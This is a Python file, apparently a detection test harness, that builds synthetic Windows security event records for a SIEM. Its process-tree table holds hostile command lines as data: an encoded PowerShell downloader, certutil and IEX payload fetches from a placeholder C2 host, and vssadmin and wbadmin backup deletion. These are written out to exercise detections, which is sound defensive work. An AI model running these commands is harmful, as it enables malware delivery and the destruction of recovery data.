                service_name=None, service_file=None, service_account=None,
                start_type=None, ts=None) -> dict:
    """4697 – A service was installed in the system (Security channel).

    Emitted on the host where the service is registered by the SCM. Used to
    model malware/implant persistence via a newly installed service. The
    Subject is the account that installed it — SYSTEM for an SCM-brokered
    install after the attacker already holds SeCreateServicePrivilege.
    """
    domain = _get_domain(config)
    comp = _fqdn(computer, config)
    if actor_sid is None:
        actor_sid = _SID_SYSTEM
        actor_user = comp.split(".")[0].upper() + "$"
    svc_name = service_name or random.choice(_IMPLANT_SERVICE_NAMES)
    svc_file = service_file or random.choice(_IMPLANT_SERVICE_FILES).replace("{n}", svc_name)
    event_data = {
        "SubjectUserSid":    actor_sid,
        "SubjectUserName":   actor_user,
        "SubjectDomainName": domain,
        "SubjectLogonId":    "0x3e7",
        "ServiceName":       svc_name,
        "ServiceFileName":   svc_file,
        "ServiceType":       "0x10",   # SERVICE_WIN32_OWN_PROCESS
        "ServiceStartType":  str(start_type if start_type is not None else 2),  # 2 = Auto start (persistence)
        "ServiceAccount":    service_account or "LocalSystem",
    }
    return _build_event(4697, comp, event_data, success=True, ts=ts)


# 7045 is written by the Service Control Manager to the SYSTEM channel, not by LSASS to
# Security, so it is built here as its own record (like the PowerShell 4104) rather than
# through _build_event. It pairs with the Security-channel 4697 for the same install; a
# WEC subscription that collects only Security sees the 4697 alone.
_SCM_PROVIDER = "Service Control Manager"
_SCM_GUID     = "{555908d1-a6d7-4695-8e1e-26931d2012f4}"
_SCM_START_TYPES = {2: "auto start", 3: "demand start", 4: "disabled"}


def _services_pid(computer):
    """services.exe PID for a host -- stable for the boot, like _lsass_pid."""
    h = int(hashlib.md5(("services:" + computer.lower()).encode()).hexdigest()[:6], 16)
    return str(600 + (h % 300) * 4)


def _build_7045(config, *, computer, service_name, image_path, start_type=3,
                account="LocalSystem", installer_sid=None, ts=None) -> dict:
    """7045 – A service was installed in the system (System channel, SCM)."""
    ts = ts if ts is not None else time.time()
    comp = _fqdn(computer, config)
    return {
        "event_id": "7045", "event_qualifiers": "16384",
        "provider_name": _SCM_PROVIDER, "provider_guid": _SCM_GUID,
        "channel": "System", "computer_name": comp, "host_name": comp,
        "time_created": _iso_ts(ts),
        "message": _msg_7045({"ServiceName": service_name, "ImagePath": image_path,
                              "ServiceType": "user mode service",
                              "StartType": _SCM_START_TYPES.get(start_type, "demand start"),
                              "AccountName": account}),
        "keywords": "0x8080000000000000", "level_num": "4", "log_level": "Information",
        "rendering_provider": _SCM_PROVIDER, "rendering_keyword": "Classic",
        "event_result": "success", "event_action": "None",
        "task": "0", "opcode": "Info", "op_code": "0", "version": "0",
        "os_subtype": _BUILD_EVENT_OS_SUBTYPE,
        "record_id": str(_next_record_number(comp + "|System")),
        "activity_id": "",
        "process_pid": _services_pid(comp),
        "process_thread_id": str(random.randint(500, 15000)),
        "process_name": "services.exe",
        "process_path": r"C:\Windows\System32\services.exe",
        "security_user_id": installer_sid or _SID_SYSTEM,
        "event_data": {"ServiceName": service_name, "ImagePath": image_path,
                       "ServiceType": "user mode service",
                       "StartType": _SCM_START_TYPES.get(start_type, "demand start"),
                       "AccountName": account},
    }


def _build_4698(user_info, config, *, computer=None, task_name, command, arguments="",
                author=None, run_as="S-1-5-18", hidden=False, trigger="boot",
                logon_id=None, ts=None) -> dict:
    """4698 – A scheduled task was created (Security channel).

    TaskContent is the task's registration XML, which is what detections read the
    action (Command/Arguments), principal (RunAs), Hidden flag and author from."""
    domain = _get_domain(config)
    comp = _fqdn(computer or user_info["hostname"], config)
    author = author or f"{domain}\\{user_info['username']}"
    ts_val = ts if ts is not None else time.time()
    when = datetime.fromtimestamp(ts_val, tz=timezone.utc).strftime("%Y-%m-%dT%H:%M:%S")
    trig = {
        "boot":  "<BootTrigger><Enabled>true</Enabled></BootTrigger>",
        "logon": "<LogonTrigger><Enabled>true</Enabled></LogonTrigger>",
        "daily": (f"<CalendarTrigger><StartBoundary>{when}</StartBoundary><Enabled>true</Enabled>"
                  "<ScheduleByDay><DaysInterval>1</DaysInterval></ScheduleByDay></CalendarTrigger>"),
        "once":  f"<TimeTrigger><StartBoundary>{when}</StartBoundary><Enabled>true</Enabled></TimeTrigger>",
    }[trigger]
    # TaskContent is the task's XML, so its text values are XML-escaped (a redirect '>'
    # in the arguments is logged as '&gt;').
    author, command, arguments = (_xml_escape(author), _xml_escape(command),
                                  _xml_escape(arguments))
    args_el = f"<Arguments>{arguments}</Arguments>" if arguments else ""
    content = (
        '<?xml version="1.0" encoding="UTF-16"?>\r\n'
        '<Task version="1.2" xmlns="http://schemas.microsoft.com/windows/2004/02/mit/task">\r\n'
        f"  <RegistrationInfo>\r\n    <Date>{when}</Date>\r\n    <Author>{author}</Author>\r\n"
        f"    <URI>{task_name}</URI>\r\n  </RegistrationInfo>\r\n"
        f"  <Triggers>\r\n    {trig}\r\n  </Triggers>\r\n"
        f'  <Principals>\r\n    <Principal id="Author">\r\n      <UserId>{run_as}</UserId>\r\n'
        "      <RunLevel>HighestAvailable</RunLevel>\r\n    </Principal>\r\n  </Principals>\r\n"
        f"  <Settings>\r\n    <Enabled>true</Enabled>\r\n    <Hidden>{'true' if hidden else 'false'}</Hidden>\r\n"
        "  </Settings>\r\n"
        f'  <Actions Context="Author">\r\n    <Exec>\r\n      <Command>{command}</Command>\r\n'
        f"      {args_el}\r\n    </Exec>\r\n  </Actions>\r\n</Task>"
    )
    # A machine-account subject (HOST$) is the SYSTEM context of an elevated installer.
    is_machine = user_info["username"].endswith("$")
    event_data = {
        "SubjectUserSid":        _SID_SYSTEM if is_machine else _stable_user_sid(user_info["username"]),
        "SubjectUserName":       user_info["username"],
        "SubjectDomainName":     domain,
        "SubjectLogonId":        logon_id or _new_logon_id(),
        "TaskName":              task_name,
        "TaskContent":           content,
        "ClientProcessStartKey": str(random.randint(10**15, 10**16 - 1)),
        "ClientProcessId":       str(random.randint(1000, 30000)),
        "ParentProcessId":       str(random.randint(600, 1200)),
        "RpcCallClientLocality": "0",
        "FQDN":                  comp,
    }
    return _build_event(4698, comp, event_data, success=True, ts=ts)


def _build_5140(user_info, config, *, computer, share_name, share_path,
                ip=None, logon_id=None, access_mask="0x1", ts=None) -> dict:
    """5140 – A network share object was accessed (logged on the SERVER, once per
    session per share). ShareName is the UNC form '\\\\*\\NAME'."""
    domain = _get_domain(config)
    comp = _fqdn(computer, config)
    event_data = {
        "SubjectUserSid":    _stable_user_sid(user_info["username"]),
        "SubjectUserName":   user_info["username"],
        "SubjectDomainName": domain,
        "SubjectLogonId":    logon_id or _new_logon_id(),
        "ObjectType":        "File",
        "IpAddress":         ip or user_info.get("ip") or "-",
        "IpPort":            str(random.randint(49152, 65535)),
        "ShareName":         share_name,
        "ShareLocalPath":    share_path,
        "AccessMask":        access_mask,
        "AccessList":        "%%4416\r\n\t\t\t\t",
    }
    return _build_event(5140, comp, event_data, success=True, ts=ts)


# 5145 access masks / access lists for the operations detections distinguish.
_5145_READ  = ("0x120089", "%%1538\r\n\t\t\t\t%%1541\r\n\t\t\t\t%%4416\r\n\t\t\t\t%%4419\r\n\t\t\t\t%%4423\r\n\t\t\t\t")
_5145_WRITE = ("0x2",      "%%4417\r\n\t\t\t\t")
_5145_PIPE  = ("0x12019f", "%%1538\r\n\t\t\t\t%%1541\r\n\t\t\t\t%%4416\r\n\t\t\t\t%%4417\r\n\t\t\t\t"
                           "%%4418\r\n\t\t\t\t%%4419\r\n\t\t\t\t%%4420\r\n\t\t\t\t%%4423\r\n\t\t\t\t%%4424\r\n\t\t\t\t")


def _build_5145(user_info, config, *, computer, share_name, share_path,
                relative_target, access=_5145_READ, ip=None, logon_id=None,
                ts=None) -> dict:
    """5145 – A network share object was checked to see whether client can be
    granted desired access (Detailed File Share; one per file/pipe touched)."""
    domain = _get_domain(config)
    comp = _fqdn(computer, config)
    mask, alist = access
    event_data = {
        "SubjectUserSid":     _stable_user_sid(user_info["username"]),
        "SubjectUserName":    user_info["username"],
        "SubjectDomainName":  domain,
        "SubjectLogonId":     logon_id or _new_logon_id(),
        "ObjectType":         "File",
        "IpAddress":          ip or user_info.get("ip") or "-",
        "IpPort":             str(random.randint(49152, 65535)),
        "ShareName":          share_name,
        "ShareLocalPath":     share_path,
        "RelativeTargetName": relative_target,
        "AccessMask":         mask,
        "AccessList":         alist,
        "AccessReason":       "-",
    }
    return _build_event(5145, comp, event_data, success=True, ts=ts)


def _build_1102(user_info, config, *, ts=None) -> dict:
    """1102 – The audit log was cleared (anti-forensics finale)."""
    domain = _get_domain(config)
    comp = _fqdn(user_info["hostname"], config)
    event_data = {
        "SubjectUserSid":    _stable_user_sid(user_info["username"]),
        "SubjectUserName":   user_info["username"],
        "SubjectDomainName": domain,
        "SubjectLogonId":    "0x%x" % random.randint(0x100000, 0x9fffff),
    }
    # Keep the default Security-Auditing provider so XSIAM models xdm.event.id=1102
    # the same way it does other Security-channel events (the Eventlog provider sends it
    # down a different modeling path where event.id doesn't resolve). Detectability > the
    # cosmetic provider name for a test harness.
    return _build_event(1102, comp, event_data, success=True, ts=ts)


# A realistic phishing→execution process tree: Office spawns hidden PowerShell, which
# drops to cmd and runs a living-off-the-land binary. Each stage's parent is the prior
# stage, so XSIAM process analytics see a coherent tree, not isolated 4688s.
_PROCESS_TREES = [
    [  # Office macro → encoded PowerShell downloader → certutil payload fetch
        ("C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE",
         "\"WINWORD.EXE\" /n \"C:\\Users\\{u}\\Downloads\\Invoice_scan.doc\"",
         "C:\\Windows\\explorer.exe"),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         "powershell.exe -nop -w hidden -ep bypass -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACA...",
         "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"),
        ("C:\\Windows\\System32\\cmd.exe",
         "cmd.exe /c certutil -urlcache -split -f http://{c2}/beacon.exe %TEMP%\\svchost.exe",
         "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"),
        ("C:\\Windows\\System32\\certutil.exe",
         "certutil -urlcache -split -f http://{c2}/beacon.exe %TEMP%\\svchost.exe",
         "C:\\Windows\\System32\\cmd.exe"),
    ],
    [  # Ransomware pre-encryption: PowerShell → vssadmin shadow delete + wbadmin
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         "powershell.exe -nop -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://{c2}/x')\"",
         "C:\\Windows\\explorer.exe"),
        ("C:\\Windows\\System32\\cmd.exe",
         "cmd.exe /c vssadmin.exe delete shadows /all /quiet",
         "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"),
        ("C:\\Windows\\System32\\vssadmin.exe",
         "vssadmin.exe delete shadows /all /quiet",
         "C:\\Windows\\System32\\cmd.exe"),
        ("C:\\Windows\\System32\\wbadmin.exe",
         "wbadmin.exe delete catalog -quiet",
         "C:\\Windows\\System32\\cmd.exe"),
    ],
]


def _build_process_tree(user_info, config, c2_ip=None, ts=None) -> list:
    """Return a list of linked 4688 JSON records forming a realistic execution tree."""
    tree = random.choice(_PROCESS_TREES)
    c2 = c2_ip or f"{random.randint(11,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
    base = ts or time.time()
    out = []
    for i, (proc, cmd, parent) in enumerate(tree):
        cmd_f = cmd.replace("{u}", user_info["username"].split("\\")[-1]).replace("{c2}", c2)
        out.append(json.dumps(_build_4688(
            user_info, config, process_name=proc, command_line=cmd_f,
            parent_process=parent, ts=base + i)))
    return out


def _build_4625(user_info, config, *, logon_type=3, auth_pkg=None,
                sub_status=None, status=None, failure_reason=None,
                workstation_override=None, ip_override=None,
                source_workstation=None, ts=None) -> dict:
    """4625 – An account failed to log on.

    workstation_override — host that *logs* the event (computer_name).
    source_workstation   — host that *sent* the logon request (WorkstationName
                           inside event_data).  Defaults to computer_name.
    """
    domain = _get_domain(config)
    computer = _fqdn(workstation_override or user_info["hostname"], config)
    ip = ip_override if ip_override is not None else user_info.get("ip") or "-"
    port = str(random.randint(49152, 65535))

    if auth_pkg is None:
        auth_pkg = _NTLM_PACKAGE_SHORT if logon_type == 3 else _NEG_PACKAGE

    # Pick failure reason if not specified — most common is bad password.
    # _FAILURE_REASONS tuples: (status, sub_status, failure_reason_%%_code)
    if status is None and sub_status is None:
        status, sub_status, failure_reason = random.choice(_FAILURE_REASONS)
    elif status is not None and sub_status is None:
        match = next((t for t in _FAILURE_REASONS if t[0].lower() == status.lower()), None)
        sub_status = match[1] if match else "0x0"
        failure_reason = failure_reason or (match[2] if match else "%%2304")
    elif sub_status is not None and status is None:
        match = next((t for t in _FAILURE_REASONS if t[1].lower() == sub_status.lower()), None)
        status = match[0] if match else "0xC000006D"
        failure_reason = failure_reason or (match[2] if match else "%%2304")
    else:
        match = next((t for t in _FAILURE_REASONS if t[0].lower() == status.lower()), None)
        failure_reason = failure_reason or (match[2] if match else "%%2304")

    lp_category = {2: "interactive", 3: "network", 4: "service", 5: "service",
                   7: "unlock", 10: "remote", 11: "cached"}.get(logon_type, "network")
    proc_id, proc_name = random.choice(
        _LOGON_PROCESSES_BY_TYPE.get(lp_category, _LOGON_PROCESSES_DEFAULT))
    if auth_pkg == _KRB_PACKAGE:
        lp_name = "Kerberos"
    elif auth_pkg == _NTLM_PACKAGE_SHORT:
        lp_name = "NtLmSsp "
    elif auth_pkg == _NEG_PACKAGE:
        lp_name = random.choice(["User32 ", "Advapi  ", "Negotiate"])
    else:
        lp_name = random.choice(_LOGON_PROCESS_NAMES.get(lp_category, ["NtLmSsp "]))

    # For network/remote failures the Subject is NULL (auth hasn't completed).
    # For interactive/service failures the Subject is SYSTEM/machine account.
    if logon_type in (3, 10):
        subj_sid = _SID_ANON
        subj_name = "-"
        subj_domain = "-"
        subj_logon_id = "0x0"
        fail_proc_id = "0x0"
        fail_proc_name = "-"
    else:
        subj_sid = _SID_SYSTEM
        subj_name = computer.split(".")[0].upper() + "$"
        subj_domain = domain
        subj_logon_id = "0x3e7"
        fail_proc_id = proc_id
        fail_proc_name = proc_name

    target_domain = domain

    event_data = {
        "SubjectUserSid":            subj_sid,
        "SubjectUserName":           subj_name,
        "SubjectDomainName":         subj_domain,
        "SubjectLogonId":            subj_logon_id,
        "TargetUserSid":             _SID_ANON,
        "TargetUserName":            user_info["username"],
        "TargetDomainName":          target_domain,
        "Status":                    status,
        "FailureReason":             failure_reason,
        "SubStatus":                 sub_status,
        "LogonType":                 str(logon_type),
        "LogonProcessName":          lp_name,
        "AuthenticationPackageName": auth_pkg,
        "WorkstationName":           (source_workstation or computer).split(".")[0].upper(),
        "TransmittedServices":       "-",
        "LmPackageName":             "-",
        "KeyLength":                 "0",
        "ProcessId":                 fail_proc_id,
        "ProcessName":               fail_proc_name,
        "IpAddress":                 _format_logon_ip(ip, logon_type),
        "IpPort":                    str(random.randint(49152, 65535)) if logon_type in (3, 10) else "0",
    }

    with _STATE_LOCK:
        _FAIL_COUNTS[user_info["username"]] = _FAIL_COUNTS.get(user_info["username"], 0) + 1

    return _build_event(
        4625, computer, event_data, success=False, ts=ts,
    )


def _pop_open_session(hostname, username=None):
    """Pop (and return) an open logon session for a hostname, optionally filtered by user.

    Returns None if no matching session exists.  Runs under the state lock.
    """
    with _STATE_LOCK:
        sessions = _OPEN_SESSIONS.get(hostname, [])
        for i, s in enumerate(sessions):
            if username is None or s["target_user_name"] == username:
                return sessions.pop(i)
    return None


def _build_4634(session_row, config, ts=None) -> dict:
    """4634 – An account was logged off (system-generated)."""
    computer = session_row.get("computer") or session_row["workstation"]
    if "." not in computer:
        computer = f"{computer}.{_get_dns_domain(config)}"
    event_data = {
        "TargetUserSid":    session_row["target_user_sid"],
        "TargetUserName":   session_row["target_user_name"],
        "TargetDomainName": session_row["target_domain"],
        "TargetLogonId":    session_row["logon_id"],
        "LogonType":        str(session_row["logon_type"]),
    }
    return _build_event(4634, computer, event_data, success=True, ts=ts,
)


def _build_4647(session_row, config, ts=None) -> dict:
    """4647 – User initiated logoff (emitted only for interactive logon types)."""
    computer = session_row.get("computer") or session_row["workstation"]
    if "." not in computer:
        computer = f"{computer}.{_get_dns_domain(config)}"
    event_data = {
        "TargetUserSid":    session_row["target_user_sid"],
        "TargetUserName":   session_row["target_user_name"],
        "TargetDomainName": session_row["target_domain"],
        "TargetLogonId":    session_row["logon_id"],
    }
    return _build_event(4647, computer, event_data, success=True, ts=ts,
)


def _build_4648(user_info, config, *, target_user, target_server,
                process_name="C:\\Windows\\System32\\runas.exe",
                ip_override=None, ts=None) -> dict:
    """4648 – A logon was attempted using explicit credentials (runas/scheduled task)."""
    domain = _get_domain(config)
    computer = _fqdn(user_info["hostname"], config)
    ip = ip_override if ip_override is not None else user_info.get("ip") or "::1"
    is_local = target_server in ("localhost", "127.0.0.1", "::1",
                                  computer.split(".")[0].lower(),
                                  computer.lower())
    if is_local:
        ip_field = "::1"
    elif ip and "." in str(ip):
        ip_field = f"::ffff:{ip}"
    else:
        ip_field = ip or "-"
    event_data = {
        "SubjectUserSid":       _stable_user_sid(user_info["username"]),
        "SubjectUserName":      user_info["username"],
        "SubjectDomainName":    domain,
        "SubjectLogonId":       _new_logon_id(),
        "LogonGuid":            "{00000000-0000-0000-0000-000000000000}",
        "TargetUserName":       target_user,
        "TargetDomainName":     domain,
        "TargetLogonGuid":      "{00000000-0000-0000-0000-000000000000}",
        "TargetServerName":     target_server,
        "TargetInfo":           target_server,
        "ProcessId":            "0x%x" % random.randint(0x4, 0x9fff),
        "ProcessName":          process_name,
        "IpAddress":            ip_field,
        "IpPort":               "0",
    }
    return _build_event(4648, computer, event_data, success=True, ts=ts,
)


def _build_4740(user_info, config, *, source_workstation=None, ts=None) -> dict:
    """4740 – A user account was locked out (emitted by a DC).

    NOTE: TargetDomainName in 4740 is a schema quirk — it holds the
    **caller computer name** (source of the bad logon attempts), NOT
    the domain.  XSIAM reads this field as the lockout source host.
    """
    domain = _get_domain(config)
    dc_host = _get_dc_hostname(config)
    caller = source_workstation or user_info.get("hostname") or "UNKNOWN"
    caller_short = caller.split(".")[0].upper()
    event_data = {
        "TargetUserName":     user_info["username"],
        "TargetDomainName":   caller_short,
        "TargetSid":          _stable_user_sid(user_info["username"]),
        "SubjectUserSid":     _SID_SYSTEM,
        "SubjectUserName":    _get_dc_short(config) + "$",
        "SubjectDomainName":  domain,
        "SubjectLogonId":     "0x3e7",
    }
    return _build_event(4740, dc_host, event_data, success=True, ts=ts)


# Privileges assigned during admin/elevated logons
_ADMIN_PRIVILEGES = [
    "SeAssignPrimaryTokenPrivilege", "SeTcbPrivilege", "SeSecurityPrivilege",
    "SeTakeOwnershipPrivilege", "SeLoadDriverPrivilege", "SeBackupPrivilege",
    "SeRestorePrivilege", "SeDebugPrivilege", "SeAuditPrivilege",
    "SeSystemEnvironmentPrivilege", "SeImpersonatePrivilege",
    "SeDelegateSessionUserImpersonatePrivilege",
]
_SERVICE_PRIVILEGES = [
    "SeAssignPrimaryTokenPrivilege", "SeTcbPrivilege", "SeSecurityPrivilege",
    "SeTakeOwnershipPrivilege", "SeLoadDriverPrivilege", "SeBackupPrivilege",
    "SeRestorePrivilege", "SeDebugPrivilege", "SeAuditPrivilege",
    "SeSystemEnvironmentPrivilege", "SeImpersonatePrivilege",
    "SeDelegateSessionUserImpersonatePrivilege",
]
_NORMAL_USER_PRIVILEGES = [
    "SeSecurityPrivilege", "SeBackupPrivilege", "SeRestorePrivilege",
    "SeDebugPrivilege", "SeImpersonatePrivilege",
]


def _build_4672(user_info, config, *, logon_id=None, is_admin=False,
                is_service=False, sid_override=None, domain_override=None,
                ts=None) -> dict:
    """4672 – Special privileges assigned to new logon."""
    domain = domain_override or _get_domain(config)
    computer = _fqdn(user_info["hostname"], config)
    if is_service:
        privs = _SERVICE_PRIVILEGES
    elif is_admin:
        privs = _ADMIN_PRIVILEGES
    else:
        privs = random.sample(_NORMAL_USER_PRIVILEGES,
                              k=random.randint(2, len(_NORMAL_USER_PRIVILEGES)))
    event_data = {
        "SubjectUserSid":    sid_override or _stable_user_sid(user_info["username"]),
        "SubjectUserName":   user_info["username"],
        "SubjectDomainName": domain,
        "SubjectLogonId":    logon_id or _new_logon_id(),
        "PrivilegeList":     " ".join(privs),
    }
    return _build_event(4672, computer, event_data, success=True, ts=ts)


def _build_4688(user_info, config, *, process_name, command_line="",
                parent_process="C:\\Windows\\explorer.exe",
                logon_id=None, sid_override=None, domain_override=None,
                ts=None) -> dict:
    """4688 – A new process has been created."""
    domain = _get_domain(config)
    target_domain = domain_override or domain
    computer = _fqdn(user_info["hostname"], config)
    new_pid = "0x%x" % random.randint(0x200, 0xffff)
    parent_pid = "0x%x" % random.randint(0x100, 0x9fff)
    event_data = {
        "SubjectUserSid":    _SID_SYSTEM,
        "SubjectUserName":   computer.split(".")[0].upper() + "$",
        "SubjectDomainName": domain,
        "SubjectLogonId":    "0x3e7",
        "NewProcessId":      new_pid,
        "NewProcessName":    process_name,
        "TokenElevationType":"%%1936",
        "ProcessId":         parent_pid,
        "CommandLine":       command_line,
        "TargetUserSid":     sid_override or _stable_user_sid(user_info["username"]),
        "TargetUserName":    user_info["username"],
        "TargetDomainName":  target_domain,
        "TargetLogonId":     logon_id or _new_logon_id(),
        "ParentProcessName": parent_process,
        "MandatoryLabel":    "S-1-16-12288",
    }
    return _build_event(4688, computer, event_data, success=True, ts=ts)


def _build_4689(user_info, config, *, process_name, process_id=None,
                logon_id=None, sid_override=None, domain_override=None,
                ts=None) -> dict:
    """4689 – A process has exited."""
    domain = domain_override or _get_domain(config)
    computer = _fqdn(user_info["hostname"], config)
    event_data = {
        "SubjectUserSid":    sid_override or _stable_user_sid(user_info["username"]),
        "SubjectUserName":   user_info["username"],
        "SubjectDomainName": domain,
        "SubjectLogonId":    logon_id or _new_logon_id(),
        "Status":            "0x0",
        "ProcessId":         process_id or ("0x%x" % random.randint(0x200, 0xffff)),
        "ProcessName":       process_name,
    }
    return _build_event(4689, computer, event_data, success=True, ts=ts)


def _build_4767(user_info, config, *, unlocked_by="Administrator", ts=None) -> dict:
    """4767 – A user account was unlocked (emitted by a DC)."""
    domain = _get_domain(config)
    dc_host = _get_dc_hostname(config)
    event_data = {
        "TargetUserName":    user_info["username"],
        "TargetDomainName":  domain,
        "TargetSid":         _stable_user_sid(user_info["username"]),
        "SubjectUserSid":    _stable_user_sid(unlocked_by),
        "SubjectUserName":   unlocked_by,
        "SubjectDomainName": domain,
        "SubjectLogonId":    _new_logon_id(),
    }
    return _build_event(4767, dc_host, event_data, success=True, ts=ts)


# Access mask -> AccessList message code. The old table mapped the DS rights (0x1..0x100)
# onto the standard-rights %%153x codes, so a Read Property (0x10) event was logged as
# "%%1537" (DELETE). Corrected against msobjs.dll. _threat_dcsync is unaffected: it uses
# only 0x100 -> %%7688, which is identical in both tables — which is precisely why it
# fires while the 4662-heavy generators do not.
_ACCESS_MASK_TO_LIST = {
    "0x1":      "%%7680",   # Create Child
    "0x2":      "%%7681",   # Delete Child
    "0x4":      "%%7682",   # List Contents
    "0x8":      "%%7683",   # Write Self
    "0x10":     "%%7684",   # Read Property
    "0x20":     "%%7685",   # Write Property
    "0x40":     "%%7686",   # Delete Tree
    "0x80":     "%%7687",   # List Object
    "0x100":    "%%7688",   # Control Access
    "0x10000":  "%%1537",   # DELETE
    "0x20000":  "%%1538",   # READ_CONTROL
    "0x40000":  "%%1539",   # WRITE_DAC
    "0x80000":  "%%1540",   # WRITE_OWNER
}


def _build_4662(user_info, config, *, object_type, object_name,
                access_mask="0x100", properties="", operation_type="Object Access",
                logon_id=None, ts=None) -> dict:
    """4662 – An operation was performed on an object (Directory Service Access).

    Used for DCSync detection: replication GUIDs in properties indicate
    DS-Replication-Get-Changes / DS-Replication-Get-Changes-All.
    """
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    access_list = _ACCESS_MASK_TO_LIST.get(access_mask, "%%7688") + "\n                "
    event_data = {
        "SubjectUserSid":    _stable_user_sid(user_info["username"]),
        "SubjectUserName":   user_info["username"],
        "SubjectDomainName": domain,
        "SubjectLogonId":    logon_id or _new_logon_id(),
        "ObjectServer":      "DS",
        "ObjectType":        object_type,
        "ObjectName":        object_name,
        "OperationType":     operation_type,
        "HandleId":          "0x0",
        "AccessList":        access_list,
        "AccessMask":        access_mask,
        "Properties":        properties,
        "AdditionalInfo":    "-",
        "AdditionalInfo2":   "",
    }
    return _build_event(4662, dc_host, event_data, success=True, ts=ts)


def _build_1644(user_info, config, *, search_base, ldap_filter="(objectClass=*)",
                scope="subtree", attributes="*", visited=1, returned=1,
                used_indexes="", ts=None) -> dict:
    """1644 - Directory Service LDAP search diagnostics (DC, Directory Service log).

    Windows writes this to the Directory Service log when a client issues a search
    that exceeds the expensive-search threshold. It is the only record that names
    the *search base*, so an analytic about "who queried this container" has to
    read it: the matching 4662 says which object was touched but not that an LDAP
    query enumerated it.

    Field names and layout come from the tenant's own agent-collected 1644 rows
    (provider Microsoft-Windows-ActiveDirectory_DomainService on ExampleCorp-DC1):
    param1 search base, param2 filter, param3/param4 visited/returned entries,
    param5 client "addr:port", param6 scope, param7 attribute selection,
    param9 used indexes, param17 "DOMAIN\\user". Zero-valued counters are absent
    in the real rows and are left out here too.
    """
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    port = random.randint(49152, 65535)
    ip = user_info.get("ip") or "10.20.30.40"
    client = f"[::ffff:{ip}]:{port}"
    event_data = {
        "param1":  search_base,
        "param2":  f" ( {ldap_filter} ) ",
        "param3":  str(visited),
        "param4":  str(returned),
        "param5":  client,
        "param6":  scope,
        "param7":  attributes,
        "param9":  used_indexes or "idx_objectClass:1:N;",
        "param17": f"{domain}\\{user_info['username']}",
    }
    return _build_event(1644, dc_host, event_data, success=True, ts=ts)


def _build_4656(user_info, config, *, object_type, object_name,
                process_name, access_mask="0x1F0FFF",
                handle_id=None, process_id=None,
                logon_id=None, ts=None) -> dict:
    """4656 – A handle to an object was requested.

    Used for LSASS credential dumping detection: a non-system process
    requesting a handle to lsass.exe with high-privilege access mask.
    """
    domain = _get_domain(config)
    computer = _fqdn(user_info["hostname"], config)
    event_data = {
        "SubjectUserSid":    _stable_user_sid(user_info["username"]),
        "SubjectUserName":   user_info["username"],
        "SubjectDomainName": domain,
        "SubjectLogonId":    logon_id or _new_logon_id(),
        "ObjectServer":      "Security",
        "ObjectType":        object_type,
        "ObjectName":        object_name,
        "HandleId":          handle_id or ("0x%x" % random.randint(0x100, 0xffff)),
        "TransactionId":     "{00000000-0000-0000-0000-000000000000}",
        "AccessList":        "%%4484\r\n\t\t\t\t%%4416",
        "AccessReason":      "-",
        "AccessMask":        access_mask,
        "PrivilegeList":     "-",
        "RestrictedSidCount": "0",
        "ProcessId":         process_id or ("0x%x" % random.randint(0x200, 0xffff)),
        "ProcessName":       process_name,
        "ResourceAttributes": "-",
    }
    return _build_event(4656, computer, event_data, success=True, ts=ts)


def _build_4663(user_info, config, *, object_type, object_name,
                process_name, access_mask="0x10", handle_id=None,
                process_id=None, logon_id=None, ts=None) -> dict:
    """4663 – An attempt was made to access an object.

    Follows 4656; indicates the actual read/write on the object handle.
    """
    domain = _get_domain(config)
    computer = _fqdn(user_info["hostname"], config)
    event_data = {
        "SubjectUserSid":    _stable_user_sid(user_info["username"]),
        "SubjectUserName":   user_info["username"],
        "SubjectDomainName": domain,
        "SubjectLogonId":    logon_id or _new_logon_id(),
        "ObjectServer":      "Security",
        "ObjectType":        object_type,
        "ObjectName":        object_name,
        "HandleId":          handle_id or ("0x%x" % random.randint(0x100, 0xffff)),
        "AccessList":        "%%4416",
        "AccessMask":        access_mask,
        "ProcessId":         process_id or ("0x%x" % random.randint(0x200, 0xffff)),
        "ProcessName":       process_name,
        "ResourceAttributes": "-",
    }
    return _build_event(4663, computer, event_data, success=True, ts=ts)


def _machine_default_spns(short_name, fqdn):
    """The four SPNs AD writes on a computer joined or created through
    MachineAccountQuota, in the order 4741 lists them (one per line)."""
    return "\n\t\t".join([f"HOST/{fqdn}", f"RestrictedKrbHost/{fqdn}",
                           f"HOST/{short_name.upper()}", f"RestrictedKrbHost/{short_name.upper()}"])


def _build_4741(user_info, config, *, target_computer_name, target_sid,
                sam_account_name, dns_host_name, spns="-",
                new_uac_value="0x80", logon_id=None, ts=None) -> dict:
    """4741 – A computer account was created (DC event).

    Generated when a new computer object is created in AD — including dMSA
    objects, which are of class msDS-DelegatedManagedServiceAccount but
    registered as computer accounts.
    """
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    event_data = {
        "TargetUserName":      target_computer_name,
        "TargetDomainName":    domain,
        "TargetSid":           target_sid,
        "SubjectUserSid":      _stable_user_sid(user_info["username"]),
        "SubjectUserName":     user_info["username"],
        "SubjectDomainName":   domain,
        "SubjectLogonId":      logon_id or _new_logon_id(),
        "PrivilegeList":       "-",
        "SamAccountName":      sam_account_name,
        "DisplayName":         "-",
        "UserPrincipalName":   "-",
        "HomeDirectory":       "-",
        "HomePath":            "-",
        "ScriptPath":          "-",
        "ProfilePath":         "-",
        "UserWorkstations":    "-",
        "PasswordLastSet":     _iso_ts(ts),
        "AccountExpires":      "%%1794",
        "PrimaryGroupId":      "515",
        "AllowedToDelegateTo": "-",
        "OldUacValue":         "0x0",
        "NewUacValue":         new_uac_value,
        "UserAccountControl":  "%%2087",
        "UserParameters":      "-",
        "SidHistory":          "-",
        "LogonHours":          "%%1793",
        "DnsHostName":         dns_host_name,
        "ServicePrincipalNames": spns,
    }
    return _build_event(4741, dc_host, event_data, success=True, ts=ts)


